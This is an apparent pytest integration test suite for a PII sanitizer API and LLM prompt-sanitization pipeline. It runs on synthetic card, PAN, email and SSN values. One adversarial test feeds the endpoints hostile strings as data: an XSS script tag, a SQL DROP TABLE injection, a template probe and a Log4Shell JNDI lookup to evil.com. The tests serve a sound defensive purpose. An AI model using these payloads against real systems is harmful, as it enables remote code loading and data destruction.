"""
DataPilot OS — Adversarial Integration Test Suite for Governance API & LLM Sanitization Pipeline.
Pillar 2: Enterprise Data Governance & Automated PII Sanitizer.

Verifies end-to-end PII protection across:
- REST API endpoints (/scan, /tokenize, /detokenize, /audit, /status, /clear)
- Dataset ingestion profiling & automated PII column detection
- LLM prompt sanitization interception in SemanticPlanner
- Adversarial evasion, chaos inputs, injection attempts, and concurrency
"""

import concurrent.futures
import json
import os
import unittest.mock
from typing import Any, Dict, List

import pandas as pd
import pytest
from fastapi.testclient import TestClient

from backend.api.datasets import compute_profile_summary
from backend.core.dataset_registry import DatasetEntry, dataset_registry
from backend.governance.pii_sanitizer import PIIScanner, PIIType, pii_vault
from backend.intelligence.ollama_service import OllamaRequest, OllamaResponse, ollama_service
from backend.main import app
from modules.semantic_planner import SemanticPlanner


@pytest.fixture(autouse=True)
def clean_governance_environment():
    """Reset vault state and dataset registry before and after every test."""
    pii_vault.clear_vault()
    # Save original registry entries
    orig_datasets = dict(dataset_registry._datasets)
    orig_dfs = dict(dataset_registry._dataframes_cache)
    yield
    pii_vault.clear_vault()
    dataset_registry._datasets = orig_datasets
    dataset_registry._dataframes_cache = orig_dfs
    os.environ.pop("DATAPILOT_AUTO_MASK_PII", None)


@pytest.fixture
def client():
    return TestClient(app)


# ==============================================================================
# 1. REST API Endpoint Integration Tests
# ==============================================================================

def test_api_pii_scan_text(client: TestClient):
    """
    POST /api/governance/pii/scan with text containing Credit Card, PAN, and Email.
    Verifies 200 OK, has_pii=True, correct counts, and NO raw secret leakage.
    """
    # 4532015112830366 is a valid Visa test card number (Luhn valid)
    raw_text = "Billing details: customer card 4532015112830366, PAN ABCDE1234F, email billing@enterprise.org"
    resp = client.post("/api/governance/pii/scan", json={"text": raw_text})
    assert resp.status_code == 200

    data = resp.json()
    assert data["has_pii"] is True
    assert data["entity_counts"].get("CREDIT_CARD") == 1
    assert data["entity_counts"].get("PAN") == 1
    assert data["entity_counts"].get("EMAIL") == 1

    # Verify no raw secrets in response
    resp_str = resp.text
    assert "4532015112830366" not in resp_str
    assert "ABCDE1234F" not in resp_str
    assert "billing@enterprise.org" not in resp_str

    # Verify masked previews exist
    entities = data["detected_entities"]
    assert len(entities) == 3
    masked_values = [e["masked_value"] for e in entities]
    assert any("0366" in m for m in masked_values)
    assert any("AB****4F" in m for m in masked_values)
    assert any("b***@enterprise.org" in m for m in masked_values)


def test_api_pii_scan_dataset(client: TestClient):
    """
    POST /api/governance/pii/scan with dataset_id.
    Verifies column-level PII profiling reports.
    """
    df = pd.DataFrame({
        "account_pan": ["ABCDE1234F", "XYZAB5678C", "PQRST9876D", "MNBVC4321E", "ZXCVB8765A"],
        "customer_email": ["a@corp.com", "b@corp.com", "c@corp.com", "d@corp.com", "e@corp.com"],
        "transaction_amount": [100.5, 250.0, 49.99, 1200.0, 75.25],
    })
    entry = DatasetEntry(
        dataset_id="test_scan_ds",
        name="Scan Test Data",
        file_path="memory://test_scan_ds.csv",
        format="csv",
        row_count=5,
        column_count=3,
        knowledge_model={},
        loaded_at="2026-11-15T00:00:00Z",
        file_hash="mock_scan_hash_123",
    )
    dataset_registry.register("test_scan_ds", entry)
    dataset_registry.update_dataframe("test_scan_ds", df)

    resp = client.post("/api/governance/pii/scan", json={"dataset_id": "test_scan_ds"})
    assert resp.status_code == 200
    data = resp.json()
    assert data["has_pii"] is True
    col_reports = data["column_reports"]
    assert "account_pan" in col_reports
    assert col_reports["account_pan"]["is_pii_column"] is True
    assert "customer_email" in col_reports
    assert col_reports["customer_email"]["is_pii_column"] is True
    assert "transaction_amount" in col_reports
    assert col_reports["transaction_amount"]["is_pii_column"] is False


def test_api_pii_tokenize_and_detokenize(client: TestClient):
    """
    Submits sensitive text to /tokenize, asserts tokens generated,
    submits tokenized text to /detokenize with authorized=True, asserts original text restored.
    """
    original = "Contact compliance at officer.security@bank.co.in or call +1 415 555 2671 regarding PAN ABCDE1234F"
    tok_resp = client.post("/api/governance/pii/tokenize", json={"text": original})
    assert tok_resp.status_code == 200

    tok_data = tok_resp.json()
    sanitized = tok_data["sanitized_text"]
    assert "officer.security@bank.co.in" not in sanitized
    assert "ABCDE1234F" not in sanitized
    assert "PII_EMAIL_" in sanitized
    assert "PII_PAN_" in sanitized
    assert len(tok_data["tokens_generated"]) >= 2

    # Authorized detokenization
    detok_resp = client.post(
        "/api/governance/pii/detokenize",
        json={"text": sanitized, "authorized": True},
    )
    assert detok_resp.status_code == 200
    detok_data = detok_resp.json()
    assert detok_data["authorized"] is True
    assert detok_data["detokenized_text"] == original


def test_api_pii_detokenize_unauthorized(client: TestClient):
    """
    Submits tokenized text with authorized=False.
    Verifies 403 Forbidden rejection and zero secret leakage.
    """
    raw = "Internal incident reported by lead.analyst@fintech.io"
    tok_resp = client.post("/api/governance/pii/tokenize", json={"text": raw})
    sanitized = tok_resp.json()["sanitized_text"]

    detok_resp = client.post(
        "/api/governance/pii/detokenize",
        json={"text": sanitized, "authorized": False},
    )
    assert detok_resp.status_code == 403
    assert "Unauthorized" in detok_resp.text
    assert "lead.analyst@fintech.io" not in detok_resp.text


def test_api_governance_audit_ledger(client: TestClient):
    """
    Tokenizes multiple items and queries /audit.
    Verifies all events recorded with salted hash and masked preview,
    and asserts zero raw secret strings appear in the audit response.
    """
    card_raw = "4532015112830366"
    pan_raw = "ABCDE1234F"
    email_raw = "governance.director@securenet.org"

    client.post("/api/governance/pii/tokenize", json={"text": f"Card: {card_raw}", "dataset_id": "ds_audit"})
    client.post("/api/governance/pii/tokenize", json={"text": f"PAN: {pan_raw}", "dataset_id": "ds_audit"})
    client.post("/api/governance/pii/tokenize", json={"text": f"Email: {email_raw}", "dataset_id": "ds_other"})

    audit_resp = client.get("/api/governance/pii/audit")
    assert audit_resp.status_code == 200
    entries = audit_resp.json()
    assert len(entries) == 3

    # Ensure zero plaintext leakage in audit response payload
    audit_text = audit_resp.text
    assert card_raw not in audit_text
    assert pan_raw not in audit_text
    assert email_raw not in audit_text

    # Verify filtering by dataset_id
    filtered_resp = client.get("/api/governance/pii/audit?dataset_id=ds_audit")
    assert filtered_resp.status_code == 200
    filtered_entries = filtered_resp.json()
    assert len(filtered_entries) == 2
    assert all(e["dataset_id"] == "ds_audit" for e in filtered_entries)


def test_api_governance_status_and_clear(client: TestClient):
    """
    Tests /status telemetry reporting and /clear state wiping.
    """
    client.post("/api/governance/pii/tokenize", json={"text": "Hello user test@corp.com"})

    status_resp = client.get("/api/governance/pii/status")
    assert status_resp.status_code == 200
    data = status_resp.json()
    assert data["vault_active"] is True
    assert data["total_tokens_stored"] == 1
    assert data["audit_records_count"] == 1
    assert set(data["supported_detectors"]) == {t.value for t in PIIType}

    # Clear vault
    clear_resp = client.post("/api/governance/pii/clear")
    assert clear_resp.status_code == 200
    assert clear_resp.json()["status"] == "cleared"

    # Status after clear
    reset_resp = client.get("/api/governance/pii/status")
    reset_data = reset_resp.json()
    assert reset_data["total_tokens_stored"] == 0
    assert reset_data["audit_records_count"] == 0


# ==============================================================================
# 2. Dataset Ingestion & Profiling Governance Tests
# ==============================================================================

def test_dataset_ingestion_detects_pii_columns():
    """
    Creates and profiles synthetic customer records with email, phone, pan_number, order_amount.
    Verifies pii_profile in profile summary flags email, phone, and pan_number while order_amount is unflagged.
    """
    df = pd.DataFrame({
        "customer_email": [
            "sarah.connor@cyberdyne.com",
            "john.doe@enterprise.com",
            "kyle.reese@resistance.net",
            "miles.dyson@cyberdyne.com",
            "t800@future.org",
        ],
        "phone_number": [
            "+1 415-555-0199",
            "+1 212-555-0145",
            "+1 312-555-0182",
            "+1 415-555-0177",
            "+1 206-555-0123",
        ],
        "pan_number": [
            "ABCDE1234F",
            "FGHIJ5678K",
            "KLMNO9012P",
            "PQRST3456U",
            "UVWXY7890Z",
        ],
        "order_amount": [150.00, 230.50, 45.20, 999.99, 12.00],
    })

    entry = DatasetEntry(
        dataset_id="customer_dataset_001",
        name="Customer Billing Records",
        file_path="memory://customers.csv",
        format="csv",
        row_count=5,
        column_count=4,
        knowledge_model={},
        loaded_at="2026-11-15T00:00:00Z",
        file_hash="mock_customer_hash_123",
    )
    dataset_registry.register("customer_dataset_001", entry)
    dataset_registry.update_dataframe("customer_dataset_001", df)

    profile = compute_profile_summary(df, "customer_dataset_001", "Customer Billing Records")

    assert "pii_profile" in profile
    pii_prof = profile["pii_profile"]
    assert pii_prof["has_pii"] is True

    pii_cols = pii_prof["pii_columns"]
    assert "customer_email" in pii_cols
    assert "EMAIL" in pii_cols["customer_email"]
    assert "phone_number" in pii_cols
    assert "PHONE" in pii_cols["phone_number"]
    assert "pan_number" in pii_cols
    assert "PAN" in pii_cols["pan_number"]

    assert "order_amount" not in pii_cols

    # Verify knowledge model retention
    retrieved_entry = dataset_registry.get("customer_dataset_001")
    assert retrieved_entry is not None
    assert "pii_profile" in retrieved_entry.knowledge_model
    assert retrieved_entry.knowledge_model["pii_profile"]["has_pii"] is True


def test_dataset_auto_masking_via_environment_flag():
    """
    Verifies that enabling DATAPILOT_AUTO_MASK_PII=1 causes compute_profile_summary
    to automatically tokenize PII columns in dataset_registry.
    """
    old_mask = os.environ.get("DATAPILOT_AUTO_MASK_PII")
    os.environ["DATAPILOT_AUTO_MASK_PII"] = "1"
    try:
        df = pd.DataFrame({
            "contact_email": ["alice@vault.org", "bob@vault.org", "charlie@vault.org"],
            "metric_score": [95, 88, 76],
        })
        entry = DatasetEntry(
            dataset_id="ds_auto_mask",
            name="Auto Mask Test",
            file_path="memory://auto_mask.csv",
            format="csv",
            row_count=3,
            column_count=2,
            knowledge_model={},
            loaded_at="2026-11-15T00:00:00Z",
            file_hash="mock_auto_mask_hash_456",
        )
        dataset_registry.register("ds_auto_mask", entry)
        dataset_registry.update_dataframe("ds_auto_mask", df)

        compute_profile_summary(df, "ds_auto_mask", "Auto Mask Test")

        masked_df = dataset_registry.get_dataframe("ds_auto_mask")
        assert masked_df is not None
        # All emails must be converted to PII_EMAIL_ tokens
        for val in masked_df["contact_email"]:
            assert str(val).startswith("PII_EMAIL_")
            assert "@" not in str(val)
        # Metric score must remain untouched numeric integers
        assert list(masked_df["metric_score"]) == [95, 88, 76]
    finally:
        if old_mask is not None:
            os.environ["DATAPILOT_AUTO_MASK_PII"] = old_mask
        else:
            os.environ.pop("DATAPILOT_AUTO_MASK_PII", None)


# ==============================================================================
# 3. LLM Prompt Sanitization Interception Tests
# ==============================================================================

def test_semantic_planner_sanitizes_pii_before_llm():
    """
    Passes a raw query with sensitive customer PAN, credit card, and email to SemanticPlanner.
    Intercepts the generated prompt before dispatch to Ollama and verifies that the prompt
    contains PII_* tokens and zero instances of the raw secrets.
    """
    pan_secret = "ABCDE1234F"
    card_secret = "4532015112830366"  # Luhn valid Visa
    email_secret = "vip.client@privatebank.com"
    raw_query = f"Find spending for customer {pan_secret} with email {email_secret} and card {card_secret}"

    captured_requests: List[OllamaRequest] = []

    def fake_structured_request(request: OllamaRequest) -> OllamaResponse:
        captured_requests.append(request)
        dummy_content = json.dumps({
            "intent": "filter_data",
            "tool": "filter_data",
            "arguments": {"column": "customer_id", "value": "PII_PAN_0001"},
        })
        return OllamaResponse(
            success=True,
            content=dummy_content,
            model_used="test-llm",
        )

    with unittest.mock.patch.object(ollama_service, "structured_request", side_effect=fake_structured_request):
        result = SemanticPlanner.extract_semantic_intent(query_raw=raw_query)

    assert len(captured_requests) > 0, "SemanticPlanner must have invoked Ollama"
    first_req = captured_requests[0]

    # Verify that the prompt sent to the LLM backend contains the pseudonymized tokens
    assert "PII_PAN_" in first_req.prompt
    assert "PII_EMAIL_" in first_req.prompt
    assert "PII_CREDIT_CARD_" in first_req.prompt

    # Strict Zero-Leak Check: Zero occurrences of the raw secrets anywhere in prompt or system_prompt
    assert pan_secret not in first_req.prompt
    assert pan_secret not in (first_req.system_prompt or "")
    assert card_secret not in first_req.prompt
    assert card_secret not in (first_req.system_prompt or "")
    assert email_secret not in first_req.prompt
    assert email_secret not in (first_req.system_prompt or "")


def test_semantic_planner_sanitizes_conversation_history():
    """
    Verifies that multi-turn conversation history containing sensitive customer data
    is sanitized before inclusion in LLM prompt.
    """
    captured_requests: List[OllamaRequest] = []

    def fake_structured_request(request: OllamaRequest) -> OllamaResponse:
        captured_requests.append(request)
        return OllamaResponse(
            success=True,
            content=json.dumps({"intent": "filter_data", "tool": "filter_data", "arguments": {}}),
            model_used="test-llm",
        )

    sensitive_history = [
        {"role": "user", "content": "My email is confidential.user@healthcorp.org and SSN is 123-45-6789"},
    ]

    with unittest.mock.patch.object(ollama_service, "structured_request", side_effect=fake_structured_request):
        SemanticPlanner.plan_intent(
            query_raw="Filter my records",
            conversation_history=sensitive_history,
        )

    assert len(captured_requests) > 0
    prompt_text = captured_requests[0].prompt
    assert "confidential.user@healthcorp.org" not in prompt_text
    assert "123-45-6789" not in prompt_text
    assert "PII_EMAIL_" in prompt_text
    assert "PII_SSN_" in prompt_text


# ==============================================================================
# 4. Adversarial & Edge Case Tests
# ==============================================================================

def test_adversarial_spaced_and_masked_inputs(client: TestClient):
    """
    Tests adversarial inputs designed to evade filters:
    - PAN with lower casing
    - Credit cards with irregular hyphens and spaces
    - Emails with mixed uppercase/lowercase domains
    """
    text = "Audit records: pan abcde1234f, card 4532 - 0151 - 1283 - 0366, email USER.NAME@DOMAIN.CO.UK"
    resp = client.post("/api/governance/pii/scan", json={"text": text})
    assert resp.status_code == 200
    data = resp.json()
    assert data["has_pii"] is True
    assert data["entity_counts"].get("CREDIT_CARD") == 1
    assert data["entity_counts"].get("PAN") == 1
    assert data["entity_counts"].get("EMAIL") == 1


def test_empty_and_malformed_requests(client: TestClient):
    """
    Verifies graceful 400/404/422 responses for empty bodies, nonexistent datasets, or invalid types.
    """
    # Neither text nor dataset_id
    resp = client.post("/api/governance/pii/scan", json={})
    assert resp.status_code == 400
    assert "Either 'text' or 'dataset_id'" in resp.text

    # Nonexistent dataset_id
    resp_404 = client.post("/api/governance/pii/scan", json={"dataset_id": "nonexistent_ds_xyz"})
    assert resp_404.status_code == 404

    # Invalid audit entity_type
    resp_invalid_type = client.get("/api/governance/pii/audit?entity_type=INVALID_SECRET_TYPE")
    assert resp_invalid_type.status_code == 400

    # Tokenize empty body
    resp_empty_tok = client.post("/api/governance/pii/tokenize", json={})
    assert resp_empty_tok.status_code == 400


def test_adversarial_sql_and_script_injection_payloads(client: TestClient):
    """
    Tests malicious payloads containing SQL injection and XSS strings.
    Asserts endpoints handle inputs safely without crash or internal error.
    """
    payloads = [
        "<script>alert('XSS')</script> user@legit.com",
        "'; DROP TABLE pii_vault; -- admin@security.org",
        "{{7*7}} ${jndi:ldap://evil.com/a} ABCDE1234F",
    ]
    for p in payloads:
        scan_resp = client.post("/api/governance/pii/scan", json={"text": p})
        assert scan_resp.status_code == 200
        assert scan_resp.json()["has_pii"] is True

        tok_resp = client.post("/api/governance/pii/tokenize", json={"text": p})
        assert tok_resp.status_code == 200
        sanitized = tok_resp.json()["sanitized_text"]

        detok_resp = client.post("/api/governance/pii/detokenize", json={"text": sanitized, "authorized": True})
        assert detok_resp.status_code == 200
        assert detok_resp.json()["detokenized_text"] == p


def test_adversarial_high_concurrency_requests(client: TestClient):
    """
    Spawns concurrent worker threads executing tokenization and detokenization cycles.
    Verifies thread safety, salt consistency, and zero cross-thread corruption.
    """
    def run_worker(idx: int):
        pan = f"ABCDE{1000 + idx}F"  # 10 chars: 5 letters, 4 digits, 1 letter
        email = f"worker_{idx}@concurrency.io"
        sample_text = f"Worker {idx} PAN is {pan} and email is {email}"

        tok_res = client.post("/api/governance/pii/tokenize", json={"text": sample_text})
        assert tok_res.status_code == 200
        sanitized = tok_res.json()["sanitized_text"]
        assert email not in sanitized
        assert pan not in sanitized

        detok_res = client.post("/api/governance/pii/detokenize", json={"text": sanitized, "authorized": True})
        assert detok_res.status_code == 200
        assert detok_res.json()["detokenized_text"] == sample_text

    with concurrent.futures.ThreadPoolExecutor(max_workers=8) as executor:
        futures = [executor.submit(run_worker, i) for i in range(10, 30)]
        for f in concurrent.futures.as_completed(futures):
            f.result()

    # Verify audit ledger has exact count of all tokenized entities
    audit_resp = client.get("/api/governance/pii/audit?limit=200")
    assert audit_resp.status_code == 200
    assert len(audit_resp.json()) == 40  # 20 workers * 2 entities each
